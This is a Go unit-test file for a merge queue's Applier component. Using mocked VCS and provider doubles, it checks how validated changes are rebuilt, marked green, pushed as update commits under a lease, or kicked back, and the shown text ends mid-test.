package queue

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/mock"
	"github.com/stretchr/testify/require"
	"github.com/stretchr/testify/suite"

	"github.com/egladman/magus/internal/queue/types"
	"github.com/egladman/magus/libs/codec/json"
	magustypes "github.com/egladman/magus/types"
)

// validated is the green verdict on c's candidate built onto onto, on top of after.
func validated(c types.Change, onto, after string) types.Verdict {
	return types.Verdict{BaseCommit: base, Change: c, Decision: types.DecisionMerge, After: after, Onto: onto,
		CandidateCommit: candidateID(onto, c.Head), Method: c.Method, Depth: 1, Result: types.ResultPassed}
}

// newApplier wires an Applier to d for plan, whose verdicts arrive in one final poll.
// Every mark succeeds unless the test set [doubles.marks] first.
func newApplier(t *testing.T, d doubles, plan types.Plan, verdicts ...types.Verdict) *Applier {
	t.Helper()
	return newBatchApplier(t, d, types.VerdictBatch{Verdicts: verdicts, Done: true})
}

// newBatchApplier is newApplier with the one final poll answering batch.
func newBatchApplier(t *testing.T, d doubles, batch types.VerdictBatch) *Applier {
	t.Helper()
	d.noCheckouts()
	d.noneGreen()
	d.marks(nil)
	// A test about required checks answers them before this: a provider reading none is the default.
	d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, mock.Anything).Return(nil, nil).Maybe()
	d.src.EXPECT().Poll(mock.Anything).Return(batch, nil).Maybe()
	a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
	require.NoError(t, err)
	a.Base = "main"
	return a
}

// stackChecks answers applying's check of c's stack base: beneath its head and off the
// base.
func (d doubles) stackChecks(c types.Change) {
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, c.StackBase, c.Head).Return(true, nil).Once()
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, c.StackBase, base).Return(false, nil).Once()
}

// lists answers the provider's listing of main with changes, read once a stack is
// checked.
func (d doubles) lists(changes types.Changes) *mock.Call {
	return d.provider.EXPECT().ListChanges(mock.Anything, types.ListQuery{Base: "main"}).Return(changes, nil).Once()
}

// expectedSquash is the squash message applying writes for c, whose one commit is "change <id>".
func expectedSquash(c types.Change) string { return "* change " + c.ID }

// squashes answers the read of c's own commits applying writes its squash message from.
func (d doubles) squashes(c types.Change) {
	from := base
	if c.StackBase != "" {
		from = c.StackBase
	}
	d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, from, c.Head, []string(nil)).
		Return([]magustypes.Commit{{ID: c.Head, Subject: "change " + c.ID, Parents: []string{from}}}, nil).Once()
}

// noneGreen answers that no open change carries the queue's success when a run starts.
// A dry run does not ask.
func (d doubles) noneGreen() {
	d.provider.EXPECT().ListGreen(mock.Anything, mock.Anything, DefaultStatusContext).Return(nil, nil).Maybe()
}

// bases answers the base branch's fetches in order.
func (d doubles) bases(commits ...string) {
	for _, c := range commits {
		d.vcs.EXPECT().FetchRef(mock.Anything, clone.Root, clone.Remote, "refs/heads/main").Return(c, nil).Once()
	}
}

// rechecks answers applying's re-check of c at its head with a.
func (d doubles) rechecks(c types.Change, a types.Approval) {
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, c.Head).Return(nil)
	d.plain(c.Head)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(a, nil).Once()
}

func approvedAs(c types.Change) types.Approval {
	return types.Approval{Approved: true, Head: c.Head, Base: "main", Method: c.Method, Queued: true}
}

// rebuilds answers rebuilding c's candidate onto onto as the commit made, touching
// touched.
func (d doubles) rebuilds(c types.Change, onto, made string, touched ...string) {
	d.vcs.EXPECT().CreateCheckout(mock.Anything, clone.Root, mock.Anything, onto, "").RunAndReturn(makeCheckout).Once()
	d.vcs.EXPECT().StartMerge(mock.Anything, mock.Anything, c.Head, candidateIdentity).Return(nil).Once()
	d.vcs.EXPECT().Conflicts(mock.Anything, mock.Anything).Return(nil, nil).Once()
	d.vcs.EXPECT().Commit(mock.Anything, mock.Anything, magustypes.CheckoutCommit{CommitMeta: queueMeta("merge queue: candidate #"+c.ID, when)}).Return(made, nil).Once()
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, onto, made).Return(touched, nil).Once()
	d.vcs.EXPECT().RemoveCheckout(mock.Anything, clone.Root, mock.Anything).Return(nil).Once()
}

// status expects commit status state on c's commit, its description starting with desc.
func (d doubles) status(c types.Change, commit string, state types.CommitState, desc string) *mock.Call {
	return d.provider.EXPECT().PostStatus(mock.Anything, mock.Anything, commit, mock.MatchedBy(func(s types.CommitStatus) bool {
		return s.Context == DefaultStatusContext && s.State == state && strings.HasPrefix(s.Description, desc)
	})).Return(nil).Once()
}

// mergesAt answers the provider's merge of c at commit, which the queue's call made,
// after which the base is at after with parents, carrying tree.
func (d doubles) mergesAt(c types.Change, commit, message, after, tree string, parents ...string) *mock.Call {
	return d.mergedAt(c, commit, message, after, tree, types.MergeResult{}, parents...)
}

// mergedAt is mergesAt with the provider reporting res.
func (d doubles) mergedAt(c types.Change, commit, message, after, tree string, res types.MergeResult, parents ...string) *mock.Call {
	d.squashes(c)
	call := d.provider.EXPECT().MergeChange(mock.Anything, mock.Anything, types.MergeOptions{Commit: commit, Message: message}).Return(res, nil).Once()
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, after).Return(tree, nil).Once()
	d.vcs.EXPECT().FindCommit(mock.Anything, clone.Root, after).Return(magustypes.Commit{ID: after, Parents: parents}, nil).Maybe()
	return call
}

// green expects the success c's commit is posted right before its merge.
func (d doubles) green(c types.Change, commit string) *mock.Call {
	return d.status(c, commit, types.StateSuccess, "validated as ")
}

// cleanMerge is v's change merging at its head: rebuilt as validated onto the base, the
// base still there right before the merge, and the provider's own merge giving exactly
// the validated tree, which res says who made.
func (d doubles) cleanMerge(v types.Verdict, res types.MergeResult) (success, merge *mock.Call) {
	c := v.Change
	after := oid("after", c.ID)
	d.bases(base, base, after)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil).Once()
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	success = d.green(c, c.Head)
	merge = d.mergedAt(c, c.Head, expectedSquash(v.Change), after, "validated", res, base)
	return success, merge
}

func TestNewApplierRefusesAMissingPart(t *testing.T) {
	d := newDoubles(t)
	for name, tc := range map[string]struct {
		build func() (*Applier, error)
		want  string
	}{
		"vcs":      {func() (*Applier, error) { return NewApplier(nil, clone, d.provider, d.src, d.facts, "/s") }, "applier needs a VCS, a provider, a verdict source and build facts"},
		"provider": {func() (*Applier, error) { return NewApplier(d.vcs, clone, nil, d.src, d.facts, "/s") }, "applier needs a VCS, a provider, a verdict source and build facts"},
		"source":   {func() (*Applier, error) { return NewApplier(d.vcs, clone, d.provider, nil, d.facts, "/s") }, "applier needs a VCS, a provider, a verdict source and build facts"},
		"facts":    {func() (*Applier, error) { return NewApplier(d.vcs, clone, d.provider, d.src, nil, "/s") }, "applier needs a VCS, a provider, a verdict source and build facts"},
		"clone":    {func() (*Applier, error) { return NewApplier(d.vcs, Clone{}, d.provider, d.src, d.facts, "/s") }, "clone needs a root and a remote"},
		"relative": {func() (*Applier, error) { return NewApplier(d.vcs, clone, d.provider, d.src, d.facts, "s") }, `scratch directory "s" is not absolute`},
	} {
		_, err := tc.build()
		require.EqualError(t, err, tc.want, name)
	}
}

// I1 and I14: applying asks the provider to merge the head, pinned, only once its own
// rebuild is the validated candidate and the provider's merge gives the validated tree.
// Its success goes up right before the merge, so a provider merging on its own once the
// status passes merges then, and the merged event says who merged.
func TestAGreenChangeSucceedsRightBeforeItMergesAtItsHead(t *testing.T) {
	for name, res := range map[string]types.MergeResult{
		"merged on the queue's call":    {},
		"merged by the provider itself": {ByProvider: true},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			c := change("1", "a")
			v := validated(c, base, "")
			d.caps()
			success, merge := d.cleanMerge(v, res)
			merge.NotBefore(success)
			var out bytes.Buffer
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			a.Events = NewEvents(&out)
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
			assert.Contains(t, out.String(), `"kind":"merged","change":"1"`)
			assert.Equal(t, res.ByProvider, strings.Contains(out.String(), `"by_provider":true`))
		})
	}
}

// Main moving between applying's checks and the success leaves the change waiting: its
// merge was predicted onto a tip that is gone, and nothing goes green.
func TestABaseThatMovedRightBeforeTheSuccessLeavesTheChangeWaiting(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	moved := head("pushed to main")
	d.caps()
	d.bases(base, moved)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.waits(c, c.Head, fmt.Sprintf("main moved to %s before its merge", moved[:12]))
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// A run starts with nothing about to merge, so a success an earlier run left on an open
// change goes back to pending before anything else.
func TestARunSetsBackEverySuccessAnEarlierRunLeft(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	stale := types.GreenChange{ID: "4", Repo: "acme/acme", Head: head("4")}
	d.caps()
	list := d.provider.EXPECT().ListGreen(mock.Anything, types.ListQuery{Base: "main"}, DefaultStatusContext).Return([]types.GreenChange{stale}, nil).Once()
	revoked := d.provider.EXPECT().PostStatus(mock.Anything, types.Change{ID: "4", Repo: "acme/acme", Head: stale.Head}, stale.Head,
		types.CommitStatus{Context: DefaultStatusContext, State: types.StatePending, Description: "waiting: an earlier run stopped before merging it"}).
		Return(nil).Once().NotBefore(list)
	d.status(c, c.Head, types.StatePending, "waiting: conflicts").NotBefore(revoked)
	held := types.Verdict{BaseCommit: base, Change: c, Decision: types.DecisionWait, Code: types.CodeWaitConflictAhead, Reason: "conflicts"}
	a := newApplier(t, d, newPlan([]types.Change{c}), held)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// A success applying cannot follow through goes back to pending before applying returns:
// left green, the change would merge later onto whatever the base is by then.
func TestASuccessApplyingCannotFollowThroughGoesBackToPending(t *testing.T) {
	d := newDoubles(t)
	s := d.atomicStack()
	merge := d.mergesAtomically(s, nil)
	d.vcs.EXPECT().FetchRef(mock.Anything, clone.Root, clone.Remote, "refs/heads/main").Return("", errors.New("network down")).Once().NotBefore(merge)
	for _, c := range []types.Change{s.one, s.two} {
		d.status(c, c.Head, types.StatePending, "waiting: applying stopped before its merge: resolve main: network down").NotBefore(merge)
	}
	a := newApplier(t, d, s.plan, s.v1, s.v2)
	require.ErrorContains(t, a.Run(t.Context(), s.plan), "network down")
}

// I1: the base must carry the tree the Applier predicted, or nothing more merges on a
// base nobody validated.
func TestABaseThatDoesNotCarryThePredictedTreeStopsApplying(t *testing.T) {
	d := newDoubles(t)
	one, two := change("1", "a"), change("2", "b")
	v := validated(one, base, "")
	after := oid("after", "1")
	d.caps()
	d.bases(base, base, after)
	d.rechecks(one, approvedAs(one))
	d.rebuilds(one, base, v.CandidateCommit, "a/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: one.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, one.Head).Return(approvedAs(one), nil).Once()
	d.green(one, one.Head)
	d.mergesAt(one, one.Head, expectedSquash(v.Change), after, "other", base)
	d.status(one, one.Head, types.StatePending, "waiting: applying stopped before its merge")
	a := newApplier(t, d, newPlan([]types.Change{one}, []types.Change{two}), v, validated(two, base, ""))
	err := a.Run(t.Context(), newPlan([]types.Change{one}, []types.Change{two}))
	require.ErrorContains(t, err, fmt.Sprintf("#1 merged, but main at %s carries tree other, not the validated validated", after[:12]))
}

// I15: the base's history has the shape the merge method gives.
func TestEveryMergeMethodMustMergeInItsOwnShape(t *testing.T) {
	tip, head := base, head("1")
	for name, tc := range map[string]struct {
		method  types.MergeMethod
		parents []string
		line    []magustypes.Commit
		wantErr bool
	}{
		"squash: one commit on the tip":        {method: types.MethodSquash, parents: []string{tip}},
		"squash that kept the head":            {method: types.MethodSquash, parents: []string{tip, head}, wantErr: true},
		"merge: the tip and the head":          {method: types.MethodMerge, parents: []string{tip, head}},
		"merge that squashed":                  {method: types.MethodMerge, parents: []string{tip}, wantErr: true},
		"rebase: a line of commits on the tip": {method: types.MethodRebase, line: []magustypes.Commit{{ID: "r2", Parents: []string{"r1"}}, {ID: "r1", Parents: []string{tip}}}},
		"rebase that left a merge commit":      {method: types.MethodRebase, line: []magustypes.Commit{{ID: "r2", Parents: []string{"r1", head}}, {ID: "r1", Parents: []string{tip}}}, wantErr: true},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, "after").Return("tree", nil)
			d.vcs.EXPECT().FindCommit(mock.Anything, clone.Root, "after").Return(magustypes.Commit{ID: "after", Parents: tc.parents}, nil)
			if tc.method == types.MethodRebase {
				d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, tip, "after", []string(nil)).Return(tc.line, nil)
			}
			r := &applyRun{Applier: &Applier{vcs: d.vcs, clone: clone}, plan: newPlan()}
			err := r.mergedAs(t.Context(), change("1"), tip, "after", head, "tree", tc.method)
			if tc.wantErr {
				require.ErrorContains(t, err, fmt.Sprintf("is not what a %s merge onto", string(tc.method)))
				return
			}
			require.NoError(t, err)
		})
	}
}

// I14: where the provider's own merge would differ from the validated tree in declared
// outputs alone, applying pushes an update commit whose tree is the validated one on the
// head and the tip, authored and committed by the provider's committer, never by the
// identity the head claims, under a lease on the head, and merges that.
func TestAnUpdateCommitIsTheValidatedTreeOnTheHeadAndTheTip(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	c.Branch = "feature"
	v := validated(c, base, "")
	after := oid("after", "1")
	update := head("update")
	d.caps()
	d.bases(base, base, base, after)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, v.CandidateCommit, "a/x.go", "gen/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "plain"}, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "plain", "validated").Return([]string{"gen/x.go"}, nil).Twice()
	d.facts.EXPECT().Classify(mock.Anything, []string{"gen/x.go"}).Return(map[string]types.Writes{"gen/x.go": {Output: true}}, nil)
	d.vcs.EXPECT().RangeFiles(mock.Anything, clone.Root, base, c.Head, []string(nil)).Return([]string{"a/x.go"}, nil)
	d.facts.EXPECT().Generation(mock.Anything, []string{"gen/x.go"}, []string{"a/x.go"}).Return(types.Generation{Units: []string{"gen"}}, nil)
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, magustypes.TreeCommit{
		CommitMeta: magustypes.CommitMeta{Message: "merge main into #1 and regenerate generated files", Author: bot, Committer: bot},
		Tree:       "validated", Parents: []string{c.Head, base}}).Return(update, nil)
	push := d.vcs.EXPECT().Push(mock.Anything, clone.Root, magustypes.PushLease{Remote: clone.Remote, Ref: "refs/heads/feature", To: update, Expected: c.Head}).Return(nil).Call
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(types.Approval{Approved: true, Head: update, Base: "main", Method: c.Method, Queued: true}, nil).Once()
	success := d.green(c, update).NotBefore(push)
	d.mergesAt(c, update, expectedSquash(v.Change), after, "validated", base).NotBefore(success)
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	a.Regenerate = func(context.Context, types.Regeneration) error {
		t.Error("the update commit's outputs come from the validated tree the rebuild reproduced")
		return nil
	}
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// A change whose merge auto-resolution settles is merged through an update commit holding
// the settled file, since the provider's own merge stops on the conflict. Apply settles
// it itself twice, in its rebuild and against the tip, and takes nothing from the verdict
// but the commit it compares.
func TestAnAutoResolvedChangeMergesThroughAnUpdateCommitApplySettledItself(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	c.Branch = "feature"
	v := validated(c, base, "")
	after := oid("after", "1")
	update := head("update")
	conflicts := []magustypes.Conflict{{Path: "CHANGELOG.md", Kind: magustypes.ConflictKindContent}}
	d.caps()
	d.bases(base, base, base, after)
	d.rechecks(c, approvedAs(c))
	d.vcs.EXPECT().CreateCheckout(mock.Anything, clone.Root, mock.Anything, base, "").RunAndReturn(func(_ context.Context, _, dir, _, _ string) error {
		require.NoError(t, os.MkdirAll(dir, 0o755))
		return os.WriteFile(filepath.Join(dir, "CHANGELOG.md"), []byte("<<<<<<< markers\n"), 0o644)
	}).Once()
	d.vcs.EXPECT().StartMerge(mock.Anything, mock.Anything, c.Head, candidateIdentity).Return(nil).Once()
	d.vcs.EXPECT().Conflicts(mock.Anything, mock.Anything).Return(conflicts, nil).Once()
	d.facts.EXPECT().Classify(mock.Anything, []string{"CHANGELOG.md"}).Return(genOutput, nil)
	d.facts.EXPECT().AutoResolvable(mock.Anything, "CHANGELOG.md", []byte("a\nz\n"), []byte("a\np\nq\nz\n")).Return(chVerdict, true, nil).Twice()
	d.vcs.EXPECT().MergeBase(mock.Anything, mock.Anything, base, c.Head).Return(head("mb"), true, nil).Twice()
	d.vcs.EXPECT().ReadFileAt(mock.Anything, mock.Anything, head("mb"), "CHANGELOG.md").Return("a\nz\n", nil).Twice()
	d.vcs.EXPECT().ReadFileAt(mock.Anything, mock.Anything, base, "CHANGELOG.md").Return("a\np\nz\n", nil).Twice()
	d.vcs.EXPECT().ReadFileAt(mock.Anything, mock.Anything, c.Head, "CHANGELOG.md").Return("a\nq\nz\n", nil).Twice()
	d.vcs.EXPECT().MarkResolved(mock.Anything, mock.Anything, []string{"CHANGELOG.md"}).Return(nil).Once()
	d.vcs.EXPECT().Commit(mock.Anything, mock.Anything, magustypes.CheckoutCommit{CommitMeta: queueMeta("merge queue: candidate #1", when)}).Return(v.CandidateCommit, nil).Once()
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, base, v.CandidateCommit).Return([]string{"CHANGELOG.md"}, nil).Once()
	d.vcs.EXPECT().RemoveCheckout(mock.Anything, clone.Root, mock.Anything).Return(nil).Once()
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).
		Return(magustypes.TreeMergeResult{Tree: "plain", Conflicts: conflicts}, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "plain", "validated").Return([]string{"CHANGELOG.md"}, nil).Twice()
	d.vcs.EXPECT().ReadFileAt(mock.Anything, clone.Root, "validated", "CHANGELOG.md").Return("a\np\nq\nz\n", nil).Once()
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, magustypes.TreeCommit{
		CommitMeta: magustypes.CommitMeta{Message: "merge main into #1 and regenerate generated files\n\nThe merge queue " + chNote + ".",
			Author: bot, Committer: bot},
		Tree: "validated", Parents: []string{c.Head, base}}).Return(update, nil)
	push := d.vcs.EXPECT().Push(mock.Anything, clone.Root, magustypes.PushLease{Remote: clone.Remote, Ref: "refs/heads/feature", To: update, Expected: c.Head}).Return(nil).Call
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(types.Approval{Approved: true, Head: update, Base: "main", Method: c.Method, Queued: true}, nil).Once()
	success := d.green(c, update).NotBefore(push)
	d.mergesAt(c, update, expectedSquash(v.Change), after, "validated", base).NotBefore(success)
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	var events bytes.Buffer
	a.Events = NewEvents(&events)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
	assert.Contains(t, events.String(), fmt.Sprintf("\"kind\":\"resolved\",\"change\":\"1\",\"reason\":%s,\"commit\":\"%s\"", jsonString(t, chNote), v.CandidateCommit))
}

// jsonString is s as a JSON string literal, the way an event line carries it.
func jsonString(t *testing.T, s string) string {
	t.Helper()
	b, err := json.Marshal(s)
	require.NoError(t, err)
	return string(b)
}

// What the rebuild holds must be exactly what apply's own resolution against the tip
// makes; anything else is a difference no review covers.
func TestAResolutionTheTreeDoesNotHoldIsNotSettled(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
	require.NoError(t, err)
	r := &applyRun{Applier: a}
	conflicts := []magustypes.Conflict{{Path: "CHANGELOG.md", Kind: magustypes.ConflictKindContent}}
	d.facts.EXPECT().Classify(mock.Anything, []string{"CHANGELOG.md"}).Return(genOutput, nil)
	d.sides(base, c.Head, "CHANGELOG.md", "a\nz\n", "a\np\nz\n", "a\nq\nz\n")
	d.allows("CHANGELOG.md", "a\nz\n", "a\np\nq\nz\n", chVerdict, true)
	d.vcs.EXPECT().ReadFileAt(mock.Anything, clone.Root, "validated", "CHANGELOG.md").Return("a\nq\np\nz\n", nil)
	rd := &ready{v: validated(c, base, ""), tip: base, tree: "validated"}
	same, left, err := r.settledAsValidated(t.Context(), rd, magustypes.TreeMergeResult{Tree: "plain", Conflicts: conflicts}, []string{"CHANGELOG.md", "a/x.go"})
	require.NoError(t, err)
	assert.Empty(t, same)
	assert.Equal(t, []string{"CHANGELOG.md", "a/x.go"}, left)
}

// kicks expects c kicked back at its head with code, after re-reading its head.
func (d doubles) kicks(c types.Change, code types.Code, report string) {
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.status(c, c.Head, types.StateFailure, "kicked back")
	d.provider.EXPECT().KickBack(mock.Anything, mock.Anything, c.Head, mock.MatchedBy(func(k types.Kick) bool {
		return k.Code == code && strings.Contains(k.Report, report)
	})).Return(nil).Once()
}

// kicksWith expects c kicked back at its head with exactly want.
func (d doubles) kicksWith(c types.Change, want types.Kick) {
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.status(c, c.Head, types.StateFailure, "kicked back")
	d.provider.EXPECT().KickBack(mock.Anything, mock.Anything, c.Head, want).Return(nil).Once()
}

// waits expects c left queued at commit, its status naming reason.
func (d doubles) waits(c types.Change, commit, reason string) {
	d.status(c, commit, types.StatePending, "waiting: "+reason)
}

// updating sets up c's merge up to the update commit it needs, after the provider was
// described.
func (d doubles) updating(c types.Change, v types.Verdict) {
	d.bases(base)
	d.rechecks(c, types.Approval{Approved: true, Head: c.Head, Base: "main", Method: c.Method, Queued: true, BranchSharedWith: sharedWith[c.ID]})
	d.rebuilds(c, base, v.CandidateCommit, "gen/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "plain"}, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "plain", "validated").Return([]string{"gen/x.go"}, nil)
	d.facts.EXPECT().Classify(mock.Anything, []string{"gen/x.go"}).Return(map[string]types.Writes{"gen/x.go": {Output: true}}, nil)
	d.vcs.EXPECT().RangeFiles(mock.Anything, clone.Root, base, c.Head, []string(nil)).Return([]string{"a/x.go"}, nil)
	d.facts.EXPECT().Generation(mock.Anything, []string{"gen/x.go"}, []string{"a/x.go"}).Return(types.Generation{Units: []string{"gen"}}, nil)
}

var sharedWith = map[string][]string{"shared": {"9"}}

// An update commit is authored and committed by one identity: the provider's committer
// unless one was configured, and with neither the change waits and applying stops, since every
// change after it would need one too.
func TestAnUpdateCommitIsCommittedByTheConfiguredCommitterElseTheProviders(t *testing.T) {
	override := magustypes.Person{Name: "Release Bot", Email: "release@example.com"}
	for name, tc := range map[string]struct {
		configured magustypes.Person
		named      magustypes.Person
		want       magustypes.Person
	}{
		"the provider's":             {named: bot, want: bot},
		"a configured one overrides": {configured: override, named: bot, want: override},
		"a configured one alone":     {configured: override, want: override},
		"none":                       {},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			c := change("1", "a")
			c.Branch = "feature"
			v := validated(c, base, "")
			d.provider.EXPECT().Describe(mock.Anything, applyQuery).
				Return(types.Capabilities{StackMerge: types.StackMergeSequential, Methods: []types.MergeMethod{types.MethodSquash}, Committer: tc.named}, nil)
			d.updating(c, v)
			if tc.want == (magustypes.Person{}) {
				d.waits(c, c.Head, "needs an update commit, and no committer is configured")
			} else {
				d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, mock.MatchedBy(func(tc2 magustypes.TreeCommit) bool {
					return tc2.Author == tc.want && tc2.Committer == tc.want
				})).Return(head("update"), nil)
				d.bases(base)
				d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
				d.vcs.EXPECT().Push(mock.Anything, clone.Root, mock.Anything).Return(fmt.Errorf("push: %w", magustypes.ErrStaleLease))
				d.waits(c, c.Head, "its branch moved")
			}
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			a.Committer = tc.configured
			a.Regenerate = func(context.Context, types.Regeneration) error { return nil }
			err := a.Run(t.Context(), newPlan([]types.Change{c}))
			if tc.want == (magustypes.Person{}) {
				require.ErrorIs(t, err, types.ErrNoCommitter)
				return
			}
			require.NoError(t, err)
		})
	}
}

// An update commit goes only where the queue may push it, and only to the change it is
// for: a branch it cannot push to, or one another open change is headed at, sends the
// change back; a branch that moved waits; a push the branch refused sends it back.
func TestAnUpdateCommitGoesOnlyWhereItBelongs(t *testing.T) {
	for name, tc := range map[string]struct {
		branch string
		id     string
		push   error
		kick   string
		wait   string
		pushed bool
	}{
		"no branch":       {id: "1", kick: "the queue cannot push to its branch"},
		"a shared branch": {id: "shared", branch: "feature", kick: "its branch is also the head of #9, which would gain it too"},
		"a moved branch":  {id: "1", branch: "feature", push: fmt.Errorf("push: %w", magustypes.ErrStaleLease), wait: "its branch moved or was deleted since validation", pushed: true},
		"a refused push": {id: "1", branch: "feature", push: &magustypes.PushRejectedError{Ref: "refs/heads/feature", Reason: "protected branch hook declined"},
			kick: "its branch refused it: `protected branch hook declined`", pushed: true},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			c := change(tc.id, "a")
			c.Branch = tc.branch
			v := validated(c, base, "")
			d.caps()
			d.updating(c, v)
			if tc.pushed {
				d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, mock.Anything).Return(head("update"), nil)
				d.bases(base)
				d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
				d.vcs.EXPECT().Push(mock.Anything, clone.Root, mock.Anything).Return(tc.push)
			}
			if tc.kick != "" {
				d.kicks(c, types.CodeKickRefused, tc.kick)
			} else {
				d.waits(c, c.Head, tc.wait)
			}
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			a.Regenerate = func(context.Context, types.Regeneration) error { return nil }
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
		})
	}
}

// Nothing validation produced is trusted: a rebuild that is not the validated candidate,
// with nothing to regenerate, is validated again rather than merged.
func TestACandidateTheRebuildDoesNotReproduceIsValidatedAgain(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	d.bases(base)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, head("rebuilt"), "a/x.go")
	d.facts.EXPECT().Classify(mock.Anything, []string{"a/x.go"}).Return(map[string]types.Writes{}, nil)
	d.waits(c, c.Head, fmt.Sprintf("rebuilding its candidate gave %s, not the validated %s", head("rebuilt")[:12], v.CandidateCommit[:12]))
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// The job holding the write credential never runs a change's code: a merge needing
// outputs regenerated from code the change touched, with no bundle from validation to
// check, goes back to its author, and nothing is regenerated.
func TestAMergeNeedingRegenerationOfCodeTheChangeTouchedIsKickedBack(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	d.bases(base)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, head("rebuilt"), "gen/gen.go", "gen/x.go")
